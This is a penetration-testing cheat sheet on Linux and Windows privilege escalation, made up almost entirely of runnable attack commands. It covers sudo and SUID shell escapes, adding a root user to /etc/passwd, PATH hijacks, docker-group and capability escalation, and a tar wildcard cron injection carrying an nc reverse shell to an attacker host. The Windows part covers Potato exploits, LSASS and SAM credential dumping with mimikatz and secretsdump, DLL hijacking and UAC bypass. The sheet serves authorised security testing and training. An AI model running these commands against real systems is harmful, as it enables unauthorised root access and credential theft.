# Privilege Escalation

Going from a low-privileged shell to root (Linux) or SYSTEM/Administrator
(Windows). Enumerate first, then exploit the specific misconfiguration.

**Authorised testing only — your own machines or an engagement in scope.**

---

## Linux — automated enumeration

```bash
./linpeas.sh                 # the standard all-in-one (run and read the red/yellow)
./lse.sh -l1                 # linux-smart-enumeration
python3 linenum.py           # LinEnum
./pspy64                     # watch cron/processes run live (catch root jobs)
linux-exploit-suggester.sh   # suggest kernel exploits for this version
```

## Linux — manual checks

```bash
id ; sudo -l                                   # sudo rights (huge if misconfigured)
uname -a ; cat /etc/os-release                 # kernel / distro for exploit lookup
find / -perm -4000 -type f 2>/dev/null         # SUID binaries
getcap -r / 2>/dev/null                        # capabilities (cap_setuid etc.)
cat /etc/crontab ; ls -la /etc/cron.*          # cron jobs (writable scripts?)
find / -writable -type f 2>/dev/null | grep -v /proc
grep -r "NOPASSWD" /etc/sudoers* 2>/dev/null
cat /etc/exports 2>/dev/null                   # NFS no_root_squash
id | grep -E "docker|lxd"                       # group -> root
```

## Linux — common vectors

```bash
# sudo misconfig -> check the binary on GTFOBins, e.g.:
sudo find . -exec /bin/sh \; -quit             # if you can sudo find
sudo vim -c ':!/bin/sh'                        # if you can sudo vim
# SUID -> GTFOBins, e.g. a SUID bash:
/path/bash -p                                   # -p keeps euid=0
# writable /etc/passwd -> add a root user
openssl passwd -1 -salt x pass                  # make a hash, append: hacker:HASH:0:0::/root:/bin/bash
# PATH hijack on a cron/SUID that calls a relative binary
echo '/bin/bash' > /tmp/evil; chmod +x /tmp/evil; export PATH=/tmp:$PATH
# docker group
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# capabilities (cap_setuid on python)
python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
# kernel exploit (last resort)
searchsploit linux kernel <version>
```
> Match every SUID/sudo binary against **[GTFOBins](https://gtfobins.github.io)**.

## Windows — automated enumeration

```cmd
.\winPEASx64.exe                               :: all-in-one
```
```powershell
Import-Module .\PowerUp.ps1 ; Invoke-AllChecks  # service/registry misconfigs
# PrivescCheck.ps1 is another good scanner
```
```cmd
.\SharpUp.exe audit                            :: C# PowerUp
```

## Windows — manual checks

```cmd
whoami /priv                                   :: look for SeImpersonate / SeBackup / SeDebug
whoami /groups
systeminfo                                     :: OS + patch level (exploit lookup)
wmic qfe get HotFixID                          :: installed patches
sc query ; wmic service get name,pathname,startmode   :: services (unquoted paths?)
cmdkey /list ; reg query HKLM /f password /t REG_SZ /s   :: stored creds
```

## Windows — common vectors

```text
SeImpersonatePrivilege -> PrintSpoofer / GodPotato / JuicyPotatoNG  -> SYSTEM
Unquoted service path   -> drop a binary in the path, restart the service
Weak service perms      -> reconfig binPath to your payload (sc config / PowerUp)
AlwaysInstallElevated   -> msfvenom .msi, msiexec /quiet /i evil.msi
Stored creds / runas    -> cmdkey + runas /savecred
Kernel exploit          -> match systeminfo/HotFix with Watson / wesng
```

```bash
# find a Windows kernel exploit from systeminfo output:
wesng systeminfo.txt            # windows-exploit-suggester-ng
```
> Match living-off-the-land binaries against **LOLBAS** (lolbas-project.github.io).

---

# Advanced

## Linux — specific technique notes

```bash
# LD_PRELOAD / LD_LIBRARY_PATH via sudo env_keep
sudo LD_PRELOAD=/tmp/x.so someprog          # x.so with a constructor that spawns a shell
# sudo CVE "Baron Samedit" (sudo < 1.9.5p2) and pkexec CVE-2021-4034 (PwnKit)
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # version check / PoC reference
# capabilities abuse
getcap -r / 2>/dev/null                      # cap_setuid/cap_dac_override on python/perl -> root
python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'   # if python has cap_setuid+ep
# cron wildcard injection (script runs: tar/rsync * in a writable dir)
echo 'mkfifo /tmp/p; nc ATTACKER 4444 0</tmp/p | bash >/tmp/p' > shell.sh
touch -- '--checkpoint=1'; touch -- '--checkpoint-action=exec=sh shell.sh'   # tar wildcard
# NFS no_root_squash: mount, drop a root-owned SUID binary from the client
# container escapes
#   docker.sock writable:  docker run -v /:/mnt --rm -it alpine chroot /mnt sh
#   privileged container / CAP_SYS_ADMIN: cgroup release_agent escape
```

## Linux — picking a kernel exploit (last resort)

```bash
uname -r ; cat /etc/os-release
linux-exploit-suggester.sh                   # ranks candidates for THIS kernel
searchsploit linux kernel $(uname -r | cut -d- -f1)
# prefer a misconfig over a kernel exploit — kernel exploits crash boxes.
```

## Windows — token & service abuse

```text
SeImpersonate/SeAssignPrimaryToken -> Potato family (PrintSpoofer, GodPotato, EfsPotato)
  PrintSpoofer64.exe -i -c cmd          # service-account -> SYSTEM
SeBackup/SeRestore  -> read SAM+SYSTEM hives, or overwrite protected files
  reg save hklm\sam sam ; reg save hklm\system system   -> secretsdump offline
SeDebug             -> open LSASS, dump creds
Unquoted service path / weak service perms -> replace binary, restart service
  sc qc <svc> ; accesschk.exe -uwcqv user <svc>
AlwaysInstallElevated (both reg keys = 1) -> msiexec /quiet /qn /i evil.msi
```

## Windows — DLL hijacking & UAC

```text
DLL search-order hijack: drop a malicious DLL a privileged process loads from a writable dir
  (find with Procmon: "NAME NOT FOUND" on a .dll in a writable path)
UAC bypass (admin-but-not-elevated): fodhelper / computerdefaults / sdclt auto-elevate tricks
```

## Windows — credential access

```text
LSASS dump  -> pypykatz / mimikatz sekurlsa::logonpasswords (offline-friendly)
SAM + SYSTEM -> impacket-secretsdump -sam sam -system system LOCAL
DPAPI        -> mimikatz dpapi:: for saved browser/RDP/credential-manager secrets
Vault/cmdkey -> cmdkey /list ; runas /savecred
```

## Automated, then verify by hand

```text
Linux:   linpeas.sh | lse.sh | pspy (catch root cron) | linux-smart-enumeration
Windows: winPEAS | PowerUp Invoke-AllChecks | SharpUp | Seatbelt | PrivescCheck
Always confirm the finding manually before firing an exploit — scanners false-positive.
```

## After root/SYSTEM

```bash
# Linux: dump hashes
cat /etc/shadow                                # crack with john (unshadow) / hashcat -m 1800
# Windows: dump SAM/LSASS (see Active Directory file)
```

---

<div align="center">

**Author | Gresa Hisa**

</div>
